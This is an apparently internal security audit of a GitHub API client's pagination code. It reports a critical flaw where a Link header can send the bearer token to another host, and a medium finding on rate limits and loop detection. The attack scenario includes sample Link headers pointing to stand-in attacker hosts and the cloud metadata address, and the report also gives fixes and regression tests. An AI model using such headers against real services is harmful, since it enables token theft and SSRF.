# SEC-002 Adversarial Audit — GitHub PR File Pagination

**Primary file:** `core/github_client.py`  
**Audit Status:** **FAILED** (`P1V-001` Critical, `P1V-007` Medium)

---

### P1V-001 — Cross-Host SSRF & Bearer Token Exfiltration via `Link` Header

- **Severity:** **CRITICAL**
- **Affected component:** `core/github_client.py` — `_parse_next_link` and `GitHubRESTClient.get_pr_files`
- **Code location:** `core/github_client.py:57-70`, `165`, `193-195`
- **Evidence:**
  ```python
  parsed = urlparse(next_url)
  if parsed.scheme not in {"http", "https"} or not parsed.netloc:
      raise ExternalServiceError(f"Invalid pagination URL in Link header: {next_url}")
  return next_url
  ```
  `next_url` is then passed straight into `self._client.request("GET", next_url, params=params)` (line 165), where `self._client` attaches `Authorization: Bearer <github_installation_token>` (line 109).
- **Attack scenario:** A compromised proxy, MITM, or malicious/misconfigured `Link` header returns `Link: <https://attacker.example/collect>; rel="next"` or `<http://169.254.169.254/latest/meta-data/>; rel="next"`. `httpx.Client.request` overrides `base_url` with the full URL and transmits the GitHub installation token directly to the untrusted host.
- **Impact:** Full GitHub installation token exfiltration and SSRF (including HTTP scheme downgrade).
- **Reproducibility:** Mock page 1 response with `Link: <https://evil.example/steal>; rel="next"`; observe `httpx.MockTransport` receives a request to `https://evil.example/steal` carrying the `Authorization: Bearer ...` header.
- **Existing protection:** Only checks scheme is `http`/`https` and `netloc` is non-empty.
- **Recommended remediation:** Enforce:
  1. `parsed.scheme == base.scheme` (and `https` in production).
  2. `parsed.netloc.lower() == base.netloc.lower()`.
  3. `parsed.path == f"/repos/{full_name}/pulls/{number}/files"`.
  4. Reject userinfo (`parsed.username` / `parsed.password`) and fragments.
- **Regression test:** Assert cross-host, HTTP downgrade, wrong-repo path, and userinfo `Link` URLs all raise `ExternalServiceError` with zero follow-up requests made.

### P1V-007 — Secondary Rate-Limit & Query-Order Loop Gaps

- **Severity:** **MEDIUM**
- **Affected component:** `core/github_client.py` — `_request_response` & `get_pr_files`
- **Code location:** `core/github_client.py:119-124`, `160-163`
- **Evidence:** Secondary rate limits (`HTTP 403` with `retry-after` and non-zero `x-ratelimit-remaining`) are not classified as rate-limit errors. `seen_urls` compares raw strings rather than canonicalized `(scheme, netloc, path, sorted(parse_qsl(query)))`.
- **Recommended remediation:** Check `retry-after` on `403`, canonicalize pagination URL keys before loop check, and pass `follow_redirects=False` explicitly on `httpx.Client`.
